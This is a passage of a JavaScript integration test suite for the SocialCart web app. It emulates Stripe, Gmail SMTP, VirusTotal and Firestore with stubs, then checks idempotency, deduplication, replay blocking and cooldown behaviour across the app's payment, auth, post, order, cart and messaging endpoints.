        { id: 'usr_emu_mail_ok', username: 'emu_mail_ok', displayName: 'Emu Mail OK', email: mailOkEmail, password: pwHash, isEmailVerified: true, createdAt: new Date().toISOString() },
        { id: 'usr_emu_mail_fail', username: 'emu_mail_fail', displayName: 'Emu Mail Fail', email: mailFailEmail, password: pwHash, isEmailVerified: true, createdAt: new Date().toISOString() }
      ]);
      writeJson('products.json', [
        { id: 'prod_emu_1', sellerId: 'usr_emu_seller', title: 'Emu Item 1', price: 25, stock: 10 },
        { id: 'prod_emu_2', sellerId: 'usr_emu_seller', title: 'Emu Item 2', price: 40, stock: 10 }
      ]);
    
      let emuProc = null;
      try {
        // 1. Preload spy for dist/server.cjs (intercepts Stripe, Nodemailer, and VirusTotal v3 fetch)
        fs.writeFileSync(preloadPath, `
          const fs = require('fs');
          const Module = require('module');
          const crypto = require('crypto');
          const logFile = process.env.IDEM_EMU_LOG;
          const append = (obj) => fs.appendFileSync(logFile, JSON.stringify(obj) + '\\n', 'utf8');
          const sleep = (ms) => new Promise(r => setTimeout(r, ms));
          const stripeByIdemKey = new Map();
    
          class FakeStripe {
            constructor(_key) {
              this.paymentIntents = {
                create: async (params, opts = {}) => {
                  await sleep(80);
                  const idemKey = opts.idempotencyKey || '';
                  if (idemKey && stripeByIdemKey.has(idemKey)) {
                    return stripeByIdemKey.get(idemKey);
                  }
                  const tag = crypto.randomBytes(4).toString('hex');
                  const pi = {
                    id: 'pi_emu_' + tag,
                    client_secret: 'pi_emu_' + tag + '_secret',
                    amount: params.amount,
                    currency: params.currency || 'usd',
                    status: 'succeeded'
                  };
                  if (idemKey) stripeByIdemKey.set(idemKey, pi);
                  append({ kind: 'stripe', amount: params.amount, confirm: Boolean(params.confirm), idempotencyKey: idemKey, piId: pi.id });
                  return pi;
                }
              };
            }
          }
          FakeStripe.default = FakeStripe;
    
          const origLoad = Module._load;
          Module._load = function (request, parent, isMain) {
            if (request === 'stripe') return FakeStripe;
            const loaded = origLoad.apply(this, arguments);
            if (request === 'nodemailer' && loaded && typeof loaded.createTransport === 'function' && !loaded.__emuPatched) {
              loaded.__emuPatched = true;
              loaded.createTransport = () => ({
                sendMail: async (opts) => {
                  const to = String(opts.to || '');
                  append({ kind: 'mail', to, subject: opts.subject });
                  if (to.includes('.fail.')) {
                    throw new Error('EMU_SMTP_TRANSIENT_503');
                  }
                  return { messageId: 'emu-msg-' + Date.now() };
                }
              });
            }
            return loaded;
          };
    
          const origFetch = globalThis.fetch;
          globalThis.fetch = async (url, init) => {
            const u = String(url || '');
            if (u.includes('virustotal.com/api/v3/urls/')) {
              await sleep(120);
              const encoded = u.split('/api/v3/urls/')[1]?.split('?')[0] || '';
              let decoded = '';
              try { decoded = Buffer.from(encoded.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8'); } catch {}
              append({ kind: 'vt', url: u, decoded });
              if (decoded.includes('vt-error-emu')) {
                return new Response(JSON.stringify({ error: { message: 'Internal error' } }), { status: 500, headers: { 'Content-Type': 'application/json' } });
              }
              const malicious = decoded.includes('malware-emu') ? 3 : 0;
              return new Response(JSON.stringify({
                data: { attributes: { last_analysis_stats: { harmless: 55, undetected: 10, malicious, suspicious: 0 } } }
              }), { status: 200, headers: { 'Content-Type': 'application/json' } });
            }
            return origFetch(url, init);
          };
        `, 'utf8');
    
        const readLogs = () => fs.existsSync(emuLogPath)
          ? fs.readFileSync(emuLogPath, 'utf8').trim().split('\n').filter(Boolean).map(l => JSON.parse(l))
          : [];
    
        if (!fs.existsSync(distServer)) {
          record('API', 'A20', false, 'Stripe emulated test requires dist/server.cjs (run npm run build)', 'dist/server.cjs missing');
          record('API', 'A21', false, 'VirusTotal emulated test requires dist/server.cjs', 'dist/server.cjs missing');
          record('API', 'A22', false, 'SMTP emulated test requires dist/server.cjs', 'dist/server.cjs missing');
        } else {
          emuProc = spawn(process.execPath, ['--require', preloadPath, distServer], {
            cwd: ROOT,
            env: {
              ...process.env,
              PORT: String(emuPort),
              SOCIALCART_DATA_DIR: emuDir,
              NODE_ENV: 'production',
              SESSION_SECRET: crypto.randomBytes(32).toString('hex'),
              TRUST_PROXY: 'true',
              GLOBAL_RATE_LIMIT_MAX_REQUESTS: '5000',
              STRIPE_SECRET_KEY: 'sk_test_emu_0000000000000000000000',
              VIRUSTOTAL_API_KEY: 'vt_emu_0000000000000000000000',
              GMAIL_USER: 'emu@gmail.com',
              GMAIL_APP_PASSWORD: 'emu1 emu2 emu3 emu4',
              IDEM_EMU_LOG: emuLogPath
            },
            stdio: ['ignore', 'pipe', 'pipe']
          });
          let emuStderr = '';
          emuProc.stderr.on('data', d => { emuStderr += String(d); });
          await waitForServer(emuUrl).catch(err => { throw new Error(`Emulated server failed: ${err.message}\n${emuStderr}`); });
    
          const emuApi = async (method, reqPath, body, headers = {}) => {
            const res = await fetch(`${emuUrl}${reqPath}`, {
              method,
              headers: { ...(body !== undefined ? { 'Content-Type': 'application/json' } : {}), ...headers },
              body: body !== undefined ? JSON.stringify(body) : undefined
            });
            const text = await res.text();
            let json = null;
            try { json = JSON.parse(text); } catch {}
            const setCookies = typeof res.headers.getSetCookie === 'function' ? res.headers.getSetCookie() : (res.headers.get('set-cookie') ? [res.headers.get('set-cookie')] : []);
            const cookie = setCookies.map(c => c.split(';')[0].trim()).filter(kv => kv.includes('=') && !kv.endsWith('=')).join('; ');
            return { status: res.status, json, text, cookie };
          };
    
          const emuLogin = async (email) => (await emuApi('POST', '/api/auth/login', { identifier: email, password: emuPass })).cookie;
    
          // A20: Stripe create-intent & verify-and-charge (idempotency, cartHash 409, in-flight lock, 0002 decline)
          const sCookie = await emuLogin(stripeEmail);
          const cart1 = [{ product: { id: 'prod_emu_1' }, quantity: 1 }];
          const cart2 = [{ product: { id: 'prod_emu_2' }, quantity: 2 }];
          const intentKey = `ik_int_${RUN_ID}`;
          const [piConc1, piConc2] = await Promise.all([
            emuApi('POST', '/api/payment/create-intent', { items: cart1, currency: 'usd' }, { Cookie: sCookie, 'Idempotency-Key': intentKey }),
            emuApi('POST', '/api/payment/create-intent', { items: cart1, currency: 'usd' }, { Cookie: sCookie, 'Idempotency-Key': intentKey })
          ]);
          const piWinner = [piConc1, piConc2].find(r => r.status === 200);
          const piReplay = await emuApi('POST', '/api/payment/create-intent', { items: cart1, currency: 'usd' }, { Cookie: sCookie, 'Idempotency-Key': intentKey });
          const piMismatch = await emuApi('POST', '/api/payment/create-intent', { items: cart2, currency: 'usd' }, { Cookie: sCookie, 'Idempotency-Key': intentKey });
    
          const chargeKey = `ik_chg_${RUN_ID}`;
          const ch1 = await emuApi('POST', '/api/payment/verify-and-charge', { items: cart2 }, { Cookie: sCookie, 'Idempotency-Key': chargeKey });
          const ch2 = await emuApi('POST', '/api/payment/verify-and-charge', { items: cart2 }, { Cookie: sCookie, 'Idempotency-Key': chargeKey });
          const chMismatch = await emuApi('POST', '/api/payment/verify-and-charge', { items: cart1 }, { Cookie: sCookie, 'Idempotency-Key': chargeKey });
          const chDecline = await emuApi('POST', '/api/payment/verify-and-charge', { items: cart1, cardNumber: '4242424242420002' }, { Cookie: sCookie, 'Idempotency-Key': `ik_dec_${RUN_ID}` });
    
          const stripeCalls = readLogs().filter(x => x.kind === 'stripe');
          const intentCalls = stripeCalls.filter(x => !x.confirm);
          const chargeCalls = stripeCalls.filter(x => x.confirm);
          const a20Ok = Boolean(
            sCookie && piWinner && [piConc1.status, piConc2.status].sort().join(',') === '200,409' &&
            piReplay.status === 200 && piReplay.json?.id === piWinner.json?.id &&
            piMismatch.status === 409 &&
            ch1.status === 200 && ch2.status === 200 && ch1.json?.transactionId === ch2.json?.transactionId &&
            chMismatch.status === 409 && chDecline.status === 402 &&
            intentCalls.length === 1 && chargeCalls.length === 1 && chargeCalls[0].amount === 8000
          );
          record('API', 'A20', a20Ok,
            'Stripe create-intent & verify-and-charge (emulated real code: 409 in-flight, replay dedup, cartHash 409, 0002 decline)',
            `piConc=${piConc1.status}/${piConc2.status} piReplay=${piReplay.status} piMismatch=${piMismatch.status} ch=${ch1.status}/${ch2.status} chMismatch=${chMismatch.status} chDec=${chDecline.status} calls=int:${intentCalls.length}/chg:${chargeCalls.length}/amt:${chargeCalls[0]?.amount}`);
    
          // A21: VirusTotal v3 concurrent in-flight dedup, cache hit, malicious block & 503 fail-closed
          const vtCleanUrl = `https://example.com/emu-clean-${RUN_ID}`;
          const [vt1, vt2, vt3] = await Promise.all([
            emuApi('POST', '/api/security/scan-url', { url: vtCleanUrl }),
            emuApi('POST', '/api/security/scan-url', { url: vtCleanUrl }),
            emuApi('POST', '/api/security/scan-url', { url: vtCleanUrl })
          ]);
          const vt4 = await emuApi('POST', '/api/security/scan-url', { url: vtCleanUrl });
          const vtBad = await emuApi('POST', '/api/security/scan-url', { url: `https://example.com/malware-emu-${RUN_ID}` });
          const vtErr = await emuApi('POST', '/api/security/scan-url', { url: `https://example.com/vt-error-emu-${RUN_ID}` });
          const vtCalls = readLogs().filter(x => x.kind === 'vt');
          const vtCleanCalls = vtCalls.filter(x => x.decoded === vtCleanUrl);
          const a21Ok = Boolean(
            vt1.status === 200 && vt2.status === 200 && vt3.status === 200 && vt4.status === 200 &&
            vt1.json?.isSafe === true && vt4.json?.scannedBy?.includes('VirusTotal') &&
            vtCleanCalls.length === 1 &&
            vtBad.status === 200 && vtBad.json?.isSafe === false &&
            vtErr.status === 503 && vtErr.json?.isSafe === false
          );
          record('API', 'A21', a21Ok,
            'VirusTotal v3 scan-url (emulated real code: concurrent dedup, cache hit, malicious block, 503 fail-closed)',
            `cleanStatuses=${vt1.status}/${vt2.status}/${vt3.status}/${vt4.status} cleanCalls=${vtCleanCalls.length} bad=${vtBad.status}/${vtBad.json?.isSafe} err=${vtErr.status}/${vtErr.json?.isSafe}`);
    
          // A22: Gmail SMTP delivery + 429 cooldown + transient SMTP error cooldown rollback
          const mOkCookie = await emuLogin(mailOkEmail);
          const mOk1 = await emuApi('POST', '/api/email/send-otp', {}, { Cookie: mOkCookie });
          const mOk2 = await emuApi('POST', '/api/email/send-otp', {}, { Cookie: mOkCookie });
          const mFailCookie = await emuLogin(mailFailEmail);
          const mFail1 = await emuApi('POST', '/api/email/send-otp', {}, { Cookie: mFailCookie });
          const mFail2 = await emuApi('POST', '/api/email/send-otp', {}, { Cookie: mFailCookie });
          const mailCalls = readLogs().filter(x => x.kind === 'mail' && String(x.subject || '').includes('رمز التحقق'));
          const okCalls = mailCalls.filter(x => x.to === mailOkEmail);
          const failCalls = mailCalls.filter(x => x.to === mailFailEmail);
          const a22Ok = Boolean(
            mOk1.status === 200 && mOk1.json?.deliveryStatus === 'sent' && mOk2.status === 429 && okCalls.length === 1 &&
            mFail1.status === 200 && mFail1.json?.success === false && mFail1.json?.deliveryStatus === 'gmail_error' &&
            mFail2.status !== 429 && failCalls.length >= 2 && failCalls.length % 2 === 0
          );
          record('API', 'A22', a22Ok,
            'Gmail SMTP send-otp (emulated real code: sent + 429 cooldown + transient error cooldown rollback)',
            `ok=${mOk1.status}(${mOk1.json?.deliveryStatus})/${mOk2.status} okCalls=${okCalls.length} fail=${mFail1.status}(${mFail1.json?.deliveryStatus})/${mFail2.status} failCalls=${failCalls.length}`);
        }
    
        // A23: Real src/services/dataService.ts Firestore runTransaction tests via esbuild virtual stubs
        const storePlugin = {
          name: 'firestore-emu-stub',
          setup(build) {
            build.onResolve({ filter: /^firebase\/firestore$/ }, () => ({ path: 'virtual:firestore', namespace: 'emu' }));
            build.onResolve({ filter: /^\.\.\/lib\/firebase$/ }, () => ({ path: 'virtual:firebase', namespace: 'emu' }));
            build.onLoad({ filter: /^virtual:firebase$/, namespace: 'emu' }, () => ({
              contents: `export const db = globalThis.__EMU_DB;`,
              loader: 'js'
            }));
            build.onLoad({ filter: /^virtual:firestore$/, namespace: 'emu' }, () => ({
              contents: `
                const store = () => globalThis.__EMU_STORE;
                const clone = (v) => v === undefined ? undefined : JSON.parse(JSON.stringify(v));
                export const collection = (_db, col) => ({ col });
                export const doc = (_db, col, id) => ({ path: col + '/' + id });
                export const getDocs = async () => ({ docs: [] });
                export const getDoc = async (ref) => {
                  const d = store().docs.get(ref.path);
                  return { exists: () => Boolean(d), data: () => clone(d) };
                };
                export const setDoc = async (ref, data) => { store().docs.set(ref.path, clone(data)); };
                export const updateDoc = async (ref, patch) => {
                  const prev = store().docs.get(ref.path) || {};
                  store().docs.set(ref.path, { ...clone(prev), ...clone(patch) });
                };
                export const deleteDoc = async (ref) => { store().docs.delete(ref.path); };
                export const query = (x) => x;
                export const where = () => ({});
                export const onSnapshot = () => () => {};
                export const arrayUnion = (...items) => ({ __arrayUnion: items });
                export const runTransaction = async (_db, fn) => {
                  store().txCount += 1;
                  const pending = [];
                  const tx = {
                    get: async (ref) => {
                      const d = store().docs.get(ref.path);
                      return { exists: () => Boolean(d), data: () => clone(d) };
                    },
                    set: (ref, data) => { pending.push({ op: 'set', path: ref.path, data: clone(data) }); },
                    update: (ref, patch) => { pending.push({ op: 'update', path: ref.path, patch: clone(patch) }); }
                  };
                  const res = await fn(tx);
                  for (const w of pending) {
                    store().txWrites += 1;
                    if (w.op === 'set') store().docs.set(w.path, w.data);
                    else store().docs.set(w.path, { ...(store().docs.get(w.path) || {}), ...w.patch });
                  }
                  return res;
                };
              `,
              loader: 'js'
            }));
          }
        };
    
        await esbuildBuild({
          entryPoints: [path.join(ROOT, 'src/services/dataService.ts')],
          bundle: true,
          format: 'esm',
          platform: 'node',
          outfile: fbBundlePath,
          plugins: [storePlugin],
          define: {
            'import.meta.env.VITE_FIREBASE_API_KEY': JSON.stringify('AIzaSyEmuTestKey00000000000000000000')
          },
          logLevel: 'silent'
        });
    
        const origFetch = globalThis.fetch;
        const origWindow = globalThis.window;
        globalThis.__EMU_DB = { __emu: true };
        globalThis.__EMU_STORE = { docs: new Map(), txCount: 0, txWrites: 0 };
        globalThis.window = { dispatchEvent: () => true, addEventListener: () => {}, removeEventListener: () => {} };
        globalThis.fetch = async () => new Response(JSON.stringify({ ok: true }), { status: 200, headers: { 'Content-Type': 'application/json' } });
    
        try {
          const ds = await import(`file://${fbBundlePath}?t=${Date.now()}`);
          const emuStore = globalThis.__EMU_STORE;
    
          // 1. deleteRemoteComment idempotency
          emuStore.docs.set('posts/p1', { id: 'p1', comments: [{ id: 'c1', text: 'hi' }, { id: 'c2', text: 'keep' }] });
          const w0 = emuStore.txWrites;
          await ds.deleteRemoteComment('p1', 'c1', { userId: 'u1', username: 'u1' });
          const w1 = emuStore.txWrites;
          await ds.deleteRemoteComment('p1', 'c1', { userId: 'u1', username: 'u1' });
          const w2 = emuStore.txWrites;
          const postAfterDel = emuStore.docs.get('posts/p1');
          const delOk = postAfterDel.comments.length === 1 && postAfterDel.comments[0].id === 'c2' && w1 === w0 + 1 && w2 === w1;
    
          // 2. sendRemoteMessage dedup + deleted-participant 403 block
          emuStore.docs.set('conversations/cv1', { id: 'cv1', messages: [], unreadCountBy: {}, unreadCountById: {} });
          const msg = { id: 'm1', senderId: 'u1', text: 'hello', createdAt: new Date().toISOString(), readBy: [], readByIds: [] };
          const wm0 = emuStore.txWrites;
          const sm1 = await ds.sendRemoteMessage('cv1', msg, { u2: 1 }, undefined, { u2: 1 });
          const wm1 = emuStore.txWrites;
          const sm2 = await ds.sendRemoteMessage('cv1', msg, { u2: 2 }, undefined, { u2: 2 });
          const wm2 = emuStore.txWrites;
          emuStore.docs.set('conversations/cv_del', { id: 'cv_del', creatorDeleted: true, messages: [], unreadCountBy: { u2: 1 }, unreadCountById: { u2: 1 } });
          const smBlocked = await ds.sendRemoteMessage('cv_del', { ...msg, id: 'm2' }, { u2: 2 }, undefined, { u2: 2 });
          const cv1After = emuStore.docs.get('conversations/cv1');
          const sendOk = sm1.ok && sm2.ok && cv1After.messages.length === 1 && wm1 === wm0 + 1 && wm2 === wm1 &&
            smBlocked.ok === false && smBlocked.status === 403 && smBlocked.error === 'CONVERSATION_PARTICIPANT_DELETED';
    
          // 3. markRemoteConversationRead idempotency
          const wr0 = emuStore.txWrites;
          await ds.markRemoteConversationRead('cv1', 'u2', 'u2');
          const wr1 = emuStore.txWrites;
          await ds.markRemoteConversationRead('cv1', 'u2', 'u2');
          const wr2 = emuStore.txWrites;
          const cv1Read = emuStore.docs.get('conversations/cv1');
          const readOk = cv1Read.unreadCountById.u2 === 0 && cv1Read.messages[0].readByIds.filter(x => x === 'u2').length === 1 &&
            wr1 === wr0 + 1 && wr2 === wr1;
    
          // 4. markRemoteConversationUnread (preserves legacy unreadCountBy on deleted conv)
          await ds.markRemoteConversationUnread('cv1', 'u2', 3, 'u2');
          await ds.markRemoteConversationUnread('cv_del', 'u2', 2, 'u2');
          const cv1Unread = emuStore.docs.get('conversations/cv1');
          const cvDelUnread = emuStore.docs.get('conversations/cv_del');
          const unreadOk = cv1Unread.unreadCountById.u2 === 3 && cvDelUnread.unreadCountById.u2 === 2 && cvDelUnread.unreadCountBy.u2 === 1;
    
          record('API', 'A23', Boolean(ds.isFirebaseReady() && delOk && sendOk && readOk && unreadOk),
            'Firestore runTransaction (real dataService.ts: deleteComment, sendMessage dedup/403, markRead, markUnread)',
            `ready=${ds.isFirebaseReady()} del=${delOk} send=${sendOk} read=${readOk} unread=${unreadOk}`);
        } finally {
          globalThis.fetch = origFetch;
          globalThis.window = origWindow;
          delete globalThis.__EMU_DB;
          delete globalThis.__EMU_STORE;
        }
      } finally {
        if (emuProc && emuProc.exitCode === null) {
          emuProc.kill('SIGTERM');
          await new Promise(resolve => {
            const t = setTimeout(() => { try { emuProc.kill('SIGKILL'); } catch {} resolve(); }, 3000);
            emuProc.once('exit', () => { clearTimeout(t); resolve(); });
          });
        }
        try { fs.rmSync(emuDir, { recursive: true, force: true }); } catch {}
      }
    }
    
    async function run() {
      if (START_SERVER) {
        serverProc = spawn(process.execPath, ['--import', 'tsx', 'server.ts'], {
          cwd: process.cwd(),
          env: {
            ...process.env,
            PORT: String(PORT),
            SOCIALCART_DATA_DIR: TEMP_DATA_DIR,
            SESSION_SECRET: process.env.SESSION_SECRET || crypto.randomBytes(32).toString('hex'),
            GLOBAL_RATE_LIMIT_MAX_REQUESTS: process.env.GLOBAL_RATE_LIMIT_MAX_REQUESTS || '5000'
          },
          stdio: 'pipe'
        });
        await waitForServer(BASE_URL);
      }
      const healthRes = await api('GET', '/api/health');
      const integrations = healthRes.json?.integrations || {};
      console.log('Health integrations:', integrations);
    
      // =========================================================================
      // 2. REAL API TESTS
      // =========================================================================
      const createdUsers = [];
      const createdPostIds = [];
      const createdProdIds = [];
      const createdConvIds = [];
    
      try {
        // A1: Bot challenge single-use replay
        const { challengeId, answer, ver } = await getBotToken(true);
        const replayCh = await api('POST', '/api/auth/verify-bot-challenge', {
          challengeId,
          answer: String(answer),
          elapsedMs: 900,
          telemetry: { elapsedMs: 900 }
        });
        record('API', 'A1', ver.status === 200 && replayCh.status === 403, 'bot-challenge single-use replay blocked', `1st=${ver.status}, 2nd=${replayCh.status}`);
    
        // A2: Handshake & check-availability maxChecks
        const hs = await api('POST', '/api/auth/handshake', {});
        const hsTok = hs.json?.handshakeToken;
        record('API', 'A2', hs.status === 200 && Boolean(hsTok), 'auth handshake issued token', `status=${hs.status}`);
    
        // A3: Register User A (seller) and User B (buyer)
        const userA = await registerUser('a');
        const userB = await registerUser('b');
        createdUsers.push(userA, userB);
    
        // A4: register-verify single-use replay
        const regVerReplay = await api('POST', '/api/auth/register-verify', { email: userA.email, otpCode: userA.otp });
        record('API', 'A4', regVerReplay.status === 400 || regVerReplay.status === 404 || regVerReplay.status === 409, 'register-verify replay blocked', `status=${regVerReplay.status}`);
    
        // A5: register-init concurrent duplicate lock
        const { ver: vLock1 } = await getBotToken(true);
        const { ver: vLock2 } = await getBotToken(true);
        const lockEmail = `idem.lock.${RUN_ID}@example.com`;
        const lockUser = `idem_lk_${RUN_ID.slice(-4)}`.toLowerCase();
        const [lk1, lk2] = await Promise.all([
          api('POST', '/api/auth/register-init', { displayName: 'Lock', username: lockUser, email: lockEmail, password: `Lk#${RUN_ID}!A`, botToken: vLock1.json.botToken }, { 'x-bot-token': vLock1.json.botToken }),
          api('POST', '/api/auth/register-init', { displayName: 'Lock', username: lockUser, email: lockEmail, password: `Lk#${RUN_ID}!A`, botToken: vLock2.json.botToken }, { 'x-bot-token': vLock2.json.botToken })
        ]);
        const lkStatuses = [lk1.status, lk2.status].sort();
        record('API', 'A5', lkStatuses.includes(200) && (lkStatuses.includes(409) || lkStatuses.includes(429)), 'register-init concurrent lock blocked duplicate', `statuses=${lkStatuses.join(',')}`);
    
        // A6: POST /api/posts server-clock 5s dedup with stale createdAt
        const p1Id = uuid('post');
        const p2Id = uuid('post');
        const staleDate = new Date(Date.now() - 60 * 60 * 1000).toISOString();
        const p1 = await api('POST', '/api/posts', { id: p1Id, title: `Idem Post ${RUN_ID}`, description: 'Same desc', createdAt: staleDate }, { Cookie: userA.cookie });
        const p2 = await api('POST', '/api/posts', { id: p2Id, title: `Idem Post ${RUN_ID}`, description: 'Same desc', createdAt: staleDate }, { Cookie: userA.cookie });
        createdPostIds.push(p1Id);
        record('API', 'A6', p1.status === 200 && p2.status === 200 && p2.json?.id === p1.json?.id, 'POST /api/posts 5s server-clock dedup returns original post', `p1=${p1.json?.id}, p2=${p2.json?.id}`);
    
        // A7: POST /api/posts/sync-author no-op
        const syncNoop = await api('POST', '/api/posts/sync-author', {}, { Cookie: userA.cookie });
        record('API', 'A7', syncNoop.status === 200 && syncNoop.json?.unchanged === true && syncNoop.json?.updatedCount === 0, 'POST /api/posts/sync-author skips no-op write', JSON.stringify(syncNoop.json));
    
        // A8: POST /api/posts/:id/comments idempotency by id + 5s text dedup
        const c1Id = uuid('c');
        const c2Id = uuid('c');
        const cm1 = await api('POST', `/api/posts/${p1Id}/comments`, { id: c1Id, text: 'Unique idem comment' }, { Cookie: userB.cookie });
        const cm1Dup = await api('POST', `/api/posts/${p1Id}/comments`, { id: c1Id, text: 'Unique idem comment' }, { Cookie: userB.cookie });
        const cm2TextDup = await api('POST', `/api/posts/${p1Id}/comments`, { id: c2Id, text: 'Unique idem comment' }, { Cookie: userB.cookie });
        record('API', 'A8',
          cm1.status === 200 && cm1Dup.json?.duplicate === true && cm2TextDup.json?.duplicate === true && cm2TextDup.json?.comments?.length === 1,
          'POST /api/posts/:id/comments dedup by ID and 5s text',
          `len=${cm2TextDup.json?.comments?.length}, dup1=${cm1Dup.json?.duplicate}, dup2=${cm2TextDup.json?.duplicate}`);
    
        // A9: POST /api/posts/:id/like idempotent with desiredLiked
        const lkLike1 = await api('POST', `/api/posts/${p1Id}/like`, { desiredLiked: true }, { Cookie: userB.cookie });
        const lkLike2 = await api('POST', `/api/posts/${p1Id}/like`, { desiredLiked: true }, { Cookie: userB.cookie });
        record('API', 'A9', lkLike1.json?.likesCount === 1 && lkLike2.json?.likesCount === 1, 'POST /api/posts/:id/like idempotent with desiredLiked', `c1=${lkLike1.json?.likesCount}, c2=${lkLike2.json?.likesCount}`);
    
        // A10: POST /api/products server-clock 5s dedup with stale createdAt
        const pr1Id = uuid('prod');
        const pr2Id = uuid('prod');
        const pr1 = await api('POST', '/api/products', { id: pr1Id, title: `Idem Prod ${RUN_ID}`, description: 'Desc', price: 15, category: 'templates', createdAt: staleDate }, { Cookie: userA.cookie });
        const pr2 = await api('POST', '/api/products', { id: pr2Id, title: `Idem Prod ${RUN_ID}`, description: 'Desc', price: 15, category: 'templates', createdAt: staleDate }, { Cookie: userA.cookie });
        createdProdIds.push(pr1Id);
        record('API', 'A10', pr1.status === 200 && pr2.status === 200 && pr2.json?.id === pr1.json?.id, 'POST /api/products 5s server-clock dedup returns original product', `pr1=${pr1.json?.id}, pr2=${pr2.json?.id}`);
    
        // A11: POST /api/orders batch + idempotency + no-op unchanged + monotonic refunded/hasRatedSeller
        const ordId = uuid('ord');
        const orderPayload = {
          id: ordId,
          productId: pr1Id,
          productTitle: `Idem Prod ${RUN_ID}`,
          sellerId: userA.user.id,
          sellerUsername: userA.username,
          buyerId: userB.user.id,
          buyerUsername: userB.username,
          unitPrice: 15,
          quantity: 1,
          totalPaid: 15,
          status: 'completed',
          hasRatedSeller: false
        };
        const ord1 = await api('POST', '/api/orders', [orderPayload, orderPayload], { Cookie: userB.cookie });
        const ordMut = await api('POST', '/api/orders', { ...orderPayload, status: 'refunded', hasRatedSeller: true }, { Cookie: userB.cookie });
        const ordNoop = await api('POST', '/api/orders', { ...orderPayload, status: 'refunded', hasRatedSeller: true }, { Cookie: userB.cookie });
        const ordRevert = await api('POST', '/api/orders', { ...orderPayload, status: 'completed', hasRatedSeller: false }, { Cookie: userB.cookie });
        const ordersAfter = await api('GET', `/api/orders?userId=${userB.user.id}`, undefined, { Cookie: userB.cookie });
        const savedOrd = (ordersAfter.json || []).find(o => o.id === ordId);
        record('API', 'A11',
          ord1.status === 200 && ordMut.status === 200 && ordNoop.json?.unchanged === true && ordRevert.json?.unchanged === true &&
          savedOrd?.status === 'refunded' && savedOrd?.hasRatedSeller === true && (ordersAfter.json || []).filter(o => o.id === ordId).length === 1,
          'POST /api/orders dedup, no-op unchanged, monotonic refunded & hasRatedSeller',
          `noop=${ordNoop.json?.unchanged}, rev=${ordRevert.json?.unchanged}, status=${savedOrd?.status}, rated=${savedOrd?.hasRatedSeller}`);
    
        // A12: POST /api/products non-seller review dedup with new rev_<uuid>
        const r1Id = uuid('rev');
        const r2Id = uuid('rev');
        const revBody1 = { id: pr1Id, reviews: [{ id: r1Id, rating: 5, comment: 'Great product idem!' }] };
        const revBody2 = { id: pr1Id, reviews: [{ id: r2Id, rating: 5, comment: 'Great product idem!' }] };
        const rv1 = await api('POST', '/api/products', revBody1, { Cookie: userB.cookie });
        const rv2 = await api('POST', '/api/products', revBody2, { Cookie: userB.cookie });
        record('API', 'A12',
          rv1.status === 200 && rv2.status === 200 && (rv2.json?.reviews?.length === 1),
          'POST /api/products non-seller review dedups identical recent review',
          `reviewsLen=${rv2.json?.reviews?.length}`);
    
        // A13: POST /api/cart stale version, equal version, and persisted cart_versions.json
        const cartItem = [{ product: { id: pr1Id, sellerId: userA.user.id, title: 'T', price: 15 }, quantity: 1 }];
        const cV2 = await api('POST', '/api/cart', { items: cartItem, version: 2 }, { Cookie: userB.cookie });
        const cV1 = await api('POST', '/api/cart', { items: [], version: 1 }, { Cookie: userB.cookie });
        const cV2Eq = await api('POST', '/api/cart', { items: [], version: 2 }, { Cookie: userB.cookie });
        const cV2Same = await api('POST', '/api/cart', { items: cartItem, version: 2 }, { Cookie: userB.cookie });
        const cvFileExists = fs.existsSync(CART_VERSIONS_FILE);
        record('API', 'A13',
          cV2.status === 200 && cV1.json?.stale === true && cV2Eq.json?.stale === true && cV2Same.json?.unchanged === true && cvFileExists,
          'POST /api/cart rejects stale & equal-diff versions and persists cart_versions.json',
          `v1=${cV1.json?.stale}, v2eq=${cV2Eq.json?.stale}, v2same=${cV2Same.json?.unchanged}, file=${cvFileExists}`);
    
        // A14: POST /api/conversations text dedup + unreadCountById + no-op
        const convId = uuid('conv');
        createdConvIds.push(convId);
        const cvCreate = await api('POST', '/api/conversations', {
          id: convId,
          participantId: userA.user.id,
          type: 'social',
          messages: [{ id: uuid('msg_init'), text: 'Hello idem conv' }]
        }, { Cookie: userB.cookie });
        const cvDupText = await api('POST', '/api/conversations', {
          id: convId,
          participantId: userA.user.id,
          type: 'social',
          messages: [{ id: uuid('msg'), text: 'Hello idem conv' }]
        }, { Cookie: userB.cookie });
        const cvNewMsg = await api('POST', '/api/conversations', {
          id: convId,
          participantId: userA.user.id,
          type: 'social',
          messages: [{ id: uuid('msg'), text: 'Second distinct msg' }]
        }, { Cookie: userB.cookie });
        record('API', 'A14',
          cvCreate.status === 200 && cvDupText.json?.messages?.length === 1 && cvNewMsg.json?.messages?.length === 2 && (cvNewMsg.json?.unreadCountById?.[userA.user.id] >= 2),
          'POST /api/conversations dedups 3s text and increments unreadCountById',
          `dupLen=${cvDupText.json?.messages?.length}, newLen=${cvNewMsg.json?.messages?.length}, unreadA=${cvNewMsg.json?.unreadCountById?.[userA.user.id]}`);
    
        // A15: POST /api/conversations/:id/messages 3s media-only dedup
        const mediaItem = [{ id: 'chat_med_1', type: 'image', url: 'https://images.unsplash.com/photo-1551288049-bebda4e38f71?w=200' }];
        const ms1 = await api('POST', `/api/conversations/${convId}/messages`, { message: { id: uuid('msg'), text: '', media: mediaItem } }, { Cookie: userB.cookie });
        const ms2 = await api('POST', `/api/conversations/${convId}/messages`, { message: { id: uuid('msg'), text: '', media: mediaItem } }, { Cookie: userB.cookie });
        record('API', 'A15',
          ms1.status === 200 && ms2.status === 200 && ms2.json?.messages?.length === ms1.json?.messages?.length,
          'POST /api/conversations/:id/messages dedups 3s media-only message',
          `len1=${ms1.json?.messages?.length}, len2=${ms2.json?.messages?.length}`);
    
        // A16: PUT read/unread idempotent no-op + DELETE conversation idempotent
        const rd1 = await api('PUT', `/api/conversations/${convId}/read`, {}, { Cookie: userA.cookie });
        const rd2 = await api('PUT', `/api/conversations/${convId}/read`, {}, { Cookie: userA.cookie });
        const ur1 = await api('PUT', `/api/conversations/${convId}/unread`, { unreadCount: 1 }, { Cookie: userA.cookie });
        const ur2 = await api('PUT', `/api/conversations/${convId}/unread`, { unreadCount: 1 }, { Cookie: userA.cookie });
        const delC1 = await api('DELETE', `/api/conversations/${convId}`, undefined, { Cookie: userB.cookie });
        const delC2 = await api('DELETE', `/api/conversations/${convId}`, undefined, { Cookie: userB.cookie });
        record('API', 'A16',
          rd1.status === 200 && rd2.status === 200 && ur1.status === 200 && ur2.status === 200 && delC1.status === 200 && delC2.status === 200,
          'PUT read/unread and DELETE conversation are idempotent',
